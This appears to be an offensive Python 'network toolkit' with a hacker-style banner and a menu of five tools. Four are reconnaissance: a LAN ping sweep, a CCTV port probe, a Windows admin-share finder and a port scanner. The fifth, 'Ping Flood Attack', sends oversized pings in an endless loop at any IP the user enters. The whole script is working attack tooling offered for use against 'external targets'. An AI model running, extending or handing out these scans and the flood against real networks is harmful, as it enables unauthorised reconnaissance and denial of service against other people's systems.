#!/usr/bin/env python3
import os
import sys
import socket
import threading
import subprocess
import ipaddress
from concurrent.futures import ThreadPoolExecutor

class bcolors:
    GREEN = '\033[92m'
    RED = '\033[91m'
    YELLOW = '\033[93m'
    CYAN = '\033[96m'
    BOLD = '\033[1m'
    ENDC = '\033[0m'

def print_banner():
    os.system('cls' if os.name == 'nt' else 'clear')
    print(bcolors.GREEN + r"""
 ╔═══╗──────╔╗──────────╔╗
║╔══╝──────║║──────────║║
║╚══╦╗╔╦══╦╣║╔══╦╗─╔╦══╣║╔══╗
║╔══╣║║║╔╗║║║║╔╗║║─║║╔╗║║║══╣
║╚══╣╚╝║╚╝║║╚╣╚╝║╚═╝║╔╗║╚╬══║
╚═══╩══╩══╩╩═╩══╩═╗╔╩╝╚╩═╩══╝
───────────────────╔╝║
───────────────────╚═╝                           
                                                                      
                                                                      
    """ + bcolors.ENDC)
    print(bcolors.RED + r"""
    ╔════╗────────╔╗────────────╔╗
    ║╔╗╔╗║────────║║────────────║║
    ╚╝║║╠╩═╦══╦══╣║╔╦══╦══╦══╦═╝║
    ───║║║╔╗║╔╗║╔═╣╚╝╣╔╗║╔╗║╔╗║╔╗║
    ───║║║╚╝║╚╝║╚═╣╔╗╣╚╝║╔╗║╚╝║╚╝║
    ───╚╝╚══╩══╩══╩╝╚╣╔═╩╝╚╩══╩══╝
    ──────────────────║║
    ──────────────────╚╝
    """ + bcolors.ENDC)
    print(bcolors.CYAN + "[" + "="*60 + "]" + bcolors.ENDC)
    print(bcolors.YELLOW + bcolors.BOLD + ">> NETWORK DOMINANCE TOOLKIT - TARGET EXTERNAL SYSTEMS ONLY" + bcolors.ENDC)
    print(bcolors.YELLOW + ">> Created by Eserzet Trozan" + bcolors.ENDC)
    print(bcolors.CYAN + "[" + "="*60 + "]" + bcolors.ENDC)
    print("\n")

def network_scan():
    print(f"[{bcolors.GREEN}+{bcolors.ENDC}] Scanning network for active devices...")
    try:
        # Get local IP and network
        hostname = socket.gethostname()
        local_ip = socket.gethostbyname(hostname)
        network = ipaddress.IPv4Network(f"{local_ip}/24", strict=False)
        
        print(f"[{bcolors.GREEN}+{bcolors.ENDC}] Your IP: {local_ip}")
        print(f"[{bcolors.GREEN}+{bcolors.ENDC}] Scanning network: {network}")
        print(f"[{bcolors.GREEN}+{bcolors.ENDC}] Active devices found:")
        
        def ping_host(ip):
            try:
                result = subprocess.run(f"ping -n 1 -w 1000 {ip}", shell=True, 
                                      capture_output=True, text=True)
                if "TTL=" in result.stdout:
                    try:
                        hostname = socket.gethostbyaddr(str(ip))[0]
                    except socket.herror:
                        hostname = "Unknown"
                    print(f"    {bcolors.GREEN}{ip}{bcolors.ENDC} - {hostname}")
            except:
                pass
        
        with ThreadPoolExecutor(max_workers=50) as executor:
            executor.map(ping_host, network.hosts())
            
    except Exception as e:
        print(f"[{bcolors.RED}-{bcolors.ENDC}] Scan failed: {e}")

def cctv_scan():
    print(f"[{bcolors.GREEN}+{bcolors.ENDC}] Scanning for potential CCTV cameras...")
    common_ports = [80, 81, 443, 554, 8554, 8000, 8080, 8081]
    common_paths = [
        "/video.mjpg", "/stream", "/img/video.mjpeg",
        "/cgi-bin/mjpg/video.cgi", "/webcapture.jpg",
        "/axis-cgi/mjpg/video.cgi", "/snapshot.jpg"
    ]
    
    try:
        local_ip = socket.gethostbyname(socket.gethostname())
        network = ipaddress.IPv4Network(f"{local_ip}/24", strict=False)
        
        def scan_cctv(ip):
            for port in common_ports:
                try:
                    with socket.socket(socket.AF_INET, socket.SOCK_STREAM) as sock:
                        sock.settimeout(1)
                        result = sock.connect_ex((str(ip), port))
                        if result == 0:
                            print(f"    {bcolors.GREEN}{ip}:{port}{bcolors.ENDC} - HTTP Service Found")
                            return
                except:
                    pass
        
        with ThreadPoolExecutor(max_workers=20) as executor:
            executor.map(scan_cctv, network.hosts())
            
    except Exception as e:
        print(f"[{bcolors.RED}-{bcolors.ENDC}] CCTV scan failed: {e}")

def admin_share_scan():
    print(f"[{bcolors.GREEN}+{bcolors.ENDC}] Scanning for open admin shares...")
    try:
        local_ip = socket.gethostbyname(socket.gethostname())
        network = ipaddress.IPv4Network(f"{local_ip}/24", strict=False)
        
        def check_share(ip):
            try:
                result = subprocess.run(f"net view \\\\{ip}", shell=True, 
                                      capture_output=True, text=True, timeout=2)
                if "Shared resources" in result.stdout:
                    print(f"    {bcolors.GREEN}{ip}{bcolors.ENDC} - Shares Found")
                    for line in result.stdout.split('\n'):
                        if 'Disk' in line or 'Print' in line:
                            print(f"        {bcolors.YELLOW}{line.strip()}{bcolors.ENDC}")
            except:
                pass
        
        with ThreadPoolExecutor(max_workers=10) as executor:
            executor.map(check_share, network.hosts())
            
    except Exception as e:
        print(f"[{bcolors.RED}-{bcolors.ENDC}] Share scan failed: {e}")

def port_scan_target():
    target = input(f"[{bcolors.GREEN}?{bcolors.ENDC}] Target IP: ")
    print(f"[{bcolors.GREEN}+{bcolors.ENDC}] Scanning ports on {target}...")
    
    common_ports = [21, 22, 23, 25, 53, 80, 110, 135, 139, 143, 443, 445, 993, 995, 1723, 3306, 3389, 5900, 8080]
    
    def scan_port(port):
        try:
            with socket.socket(socket.AF_INET, socket.SOCK_STREAM) as sock:
                sock.settimeout(1)
                result = sock.connect_ex((target, port))
                if result == 0:
                    try:
                        service = socket.getservbyport(port)
                    except:
                        service = "unknown"
                    print(f"    {bcolors.GREEN}{port}/tcp{bcolors.ENDC} - {service}")
        except:
            pass
    
    with ThreadPoolExecutor(max_workers=50) as executor:
        executor.map(scan_port, common_ports)

def ping_flood():
    target = input(f"[{bcolors.GREEN}?{bcolors.ENDC}] Target IP for flood: ")
    print(f"[{bcolors.RED}!{bcolors.ENDC}] Starting ping flood against {target}...")
    print(f"[{bcolors.YELLOW}!{bcolors.ENDC}] Press Ctrl+C to stop")
    
    try:
        count = 0
        while True:
            subprocess.run(f"ping -l 65500 -n 1 {target}", 
                         shell=True, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
            count += 1
            print(f"    Packets sent: {count}", end='\r')
    except KeyboardInterrupt:
        print(f"\n[{bcolors.YELLOW}!{bcolors.ENDC}] Flood stopped")

def main():
    print_banner()
    
    while True:
        print(f"\n{bcolors.CYAN}MAIN MENU - EXTERNAL TARGETS ONLY{bcolors.ENDC}")
        print(f"{bcolors.GREEN}[1] Network Device Scanner{bcolors.ENDC}")
        print(f"{bcolors.GREEN}[2] CCTV Camera Discovery{bcolors.ENDC}")
        print(f"{bcolors.GREEN}[3] Admin Share Finder{bcolors.ENDC}")
        print(f"{bcolors.GREEN}[4] Target Port Scanner{bcolors.ENDC}")
        print(f"{bcolors.RED}[5] Ping Flood Attack{bcolors.ENDC}")
        print(f"{bcolors.YELLOW}[0] Exit Toolkit{bcolors.ENDC}")
        
        choice = input(f"\n{bcolors.BOLD}Eserzet@Network:~# {bcolors.ENDC}")
        
        if choice == '1':
            network_scan()
        elif choice == '2':
            cctv_scan()
        elif choice == '3':
            admin_share_scan()
        elif choice == '4':
            port_scan_target()
        elif choice == '5':
            ping_flood()
        elif choice == '0':
            print(f"\n[{bcolors.YELLOW}!{bcolors.ENDC}] Closing toolkit...")
            break
        else:
            print(f"[{bcolors.RED}-{bcolors.ENDC}] Invalid choice")

if __name__ == "__main__":
    main()